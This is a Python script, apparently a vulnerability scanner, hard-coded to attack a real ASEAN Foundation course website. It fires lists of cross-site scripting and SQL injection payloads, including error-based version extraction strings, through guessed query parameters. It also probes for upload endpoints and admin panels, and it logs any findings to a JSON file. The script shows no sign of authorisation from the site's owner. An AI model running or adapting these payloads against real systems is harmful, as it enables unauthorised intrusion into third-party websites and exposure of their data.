#!/usr/bin/env python3
"""
Advanced Payload Tester for ASEAN Foundation Website
Uses payloads from PayloadsAllTheThings repository
"""

import requests
import json
import time
from urllib.parse import urljoin, urlparse
from bs4 import BeautifulSoup

class AdvancedPayloadTester:
    def __init__(self, target_url):
        self.target_url = target_url
        self.domain = urlparse(target_url).netloc
        self.base_url = f"https://{self.domain}"
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.findings = []
        
    def test_advanced_xss(self):
        """Test advanced XSS payloads"""
        print("[+] Testing advanced XSS payloads...")
        
        # Advanced XSS payloads from PayloadsAllTheThings
        advanced_xss = [
            '<script>alert(1)</script>',
            '<svg onload=alert(1)>',
            '<img src=x onerror=alert(1)>',
            '<iframe src="javascript:alert(1)">',
            '<body onload=alert(1)>',
            '<input onfocus=alert(1) autofocus>',
            '<select onfocus=alert(1) autofocus>',
            '<textarea onfocus=alert(1) autofocus>',
            '<keygen onfocus=alert(1) autofocus>',
            '<details open ontoggle=alert(1)>',
            '<marquee onstart=alert(1)>',
            '<audio src onloadstart=alert(1)>',
            '<video src onloadstart=alert(1)>',
            '<embed src onload=alert(1)>',
            '<object data onload=alert(1)>',
            '<applet code onerror=alert(1)>',
            '<isindex onmouseover=alert(1)>',
            '<link rel=stylesheet onload=alert(1)>',
            '<meta onload=alert(1)>',
            '<title onload=alert(1)>'
        ]
        
        # Test in various parameters
        test_params = ['q', 'search', 'query', 'id', 'name', 'value']
        for param in test_params:
            for payload in advanced_xss:
                try:
                    test_url = f"{self.base_url}/?{param}={payload}"
                    response = self.session.get(test_url, timeout=10)
                    
                    if payload in response.text:
                        finding = {
                            'type': 'Advanced XSS',
                            'parameter': param,
                            'payload': payload,
                            'url': test_url,
                            'evidence': 'Payload reflected in response',
                            'severity': 'High'
                        }
                        self.findings.append(finding)
                        print(f"    [VULNERABLE] Advanced XSS: {param} = {payload}")
                        
                except:
                    continue
                    
    def test_sql_injection_advanced(self):
        """Test advanced SQL injection payloads"""
        print("[+] Testing advanced SQL injection payloads...")
        
        # Advanced SQL injection payloads
        advanced_sql = [
            "' OR '1'='1' --",
            "' OR 1=1#",
            "' OR 1=1/*",
            "admin' --",
            "admin' #",
            "admin'/*",
            "' UNION SELECT NULL--",
            "' UNION SELECT NULL,NULL--",
            "' UNION SELECT NULL,NULL,NULL--",
            "1' ORDER BY 1--",
            "1' ORDER BY 2--",
            "1' ORDER BY 3--",
            "1' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(VERSION(),FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.TABLES GROUP BY x)a)--",
            "1' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT VERSION()),0x7e))--",
            "1' AND UPDATEXML(1,CONCAT(0x7e,(SELECT VERSION()),0x7e),1)--"
        ]
        
        test_params = ['id', 'user', 'username', 'email', 'search']
        for param in test_params:
            for payload in advanced_sql:
                try:
                    test_url = f"{self.base_url}/?{param}={payload}"
                    response = self.session.get(test_url, timeout=10)
                    
                    # Check for SQL errors
                    sql_errors = [
                        'sql syntax', 'mysql_fetch', 'oracle error', 'postgresql error',
                        'sql server error', 'microsoft ole db', 'odbc error', 'jdbc error',
                        'syntax error', 'unclosed quotation mark', 'quoted string'
                    ]
                    
                    for error in sql_errors:
                        if error.lower() in response.text.lower():
                            finding = {
                                'type': 'Advanced SQL Injection',
                                'parameter': param,
                                'payload': payload,
                                'url': test_url,
                                'evidence': f'SQL error: {error}',
                                'severity': 'Critical'
                            }
                            self.findings.append(finding)
                            print(f"    [VULNERABLE] Advanced SQL Injection: {param} = {payload}")
                            break
                            
                except:
                    continue
                    
    def test_file_upload_vulnerabilities(self):
        """Test file upload vulnerabilities"""
        print("[+] Testing file upload vulnerabilities...")
        
        # Test for file upload endpoints
        upload_paths = [
            '/upload', '/file', '/attachment', '/media', '/files',
            '/admin/upload', '/api/upload', '/user/upload'
        ]
        
        for path in upload_paths:
            try:
                test_url = urljoin(self.base_url, path)
                response = self.session.get(test_url, timeout=10)
                
                if response.status_code < 400:
                    finding = {
                        'type': 'File Upload Endpoint',
                        'path': path,
                        'url': test_url,
                        'status_code': response.status_code,
                        'severity': 'Medium'
                    }
                    self.findings.append(finding)
                    print(f"    [FOUND] File upload endpoint: {path}")
                    
            except:
                continue
                
    def test_authentication_bypass(self):
        """Test authentication bypass techniques"""
        print("[+] Testing authentication bypass...")
        
        # Common admin paths
        admin_paths = [
            '/admin', '/administrator', '/manage', '/management',
            '/console', '/cpanel', '/webmin', '/phpmyadmin',
            '/admin.php', '/admin.html', '/admin.asp'
        ]
        
        for path in admin_paths:
            try:
                test_url = urljoin(self.base_url, path)
                response = self.session.get(test_url, timeout=10)
                
                if response.status_code == 200:
                    finding = {
                        'type': 'Potential Admin Access',
                        'path': path,
                        'url': test_url,
                        'status_code': response.status_code,
                        'severity': 'High'
                    }
                    self.findings.append(finding)
                    print(f"    [FOUND] Admin path accessible: {path}")
                    
            except:
                continue
                
    def run_advanced_tests(self):
        """Run all advanced tests"""
        print(f"[*] Starting advanced payload testing on: {self.target_url}")
        print("=" * 60)
        
        self.test_advanced_xss()
        print()
        
        self.test_sql_injection_advanced()
        print()
        
        self.test_file_upload_vulnerabilities()
        print()
        
        self.test_authentication_bypass()
        print()
        
        # Save results
        with open('advanced_test_results.json', 'w') as f:
            json.dump(self.findings, f, indent=2)
            
        print("=" * 60)
        print(f"[+] Advanced testing completed. Found {len(self.findings)} issues.")
        print(f"[+] Results saved to: advanced_test_results.json")
        
        return self.findings

if __name__ == "__main__":
    target = "https://ada.aseanfoundation.org/course-detail/digital-safety-awareness-cyber-hygiene"
    tester = AdvancedPayloadTester(target)
    findings = tester.run_advanced_tests()

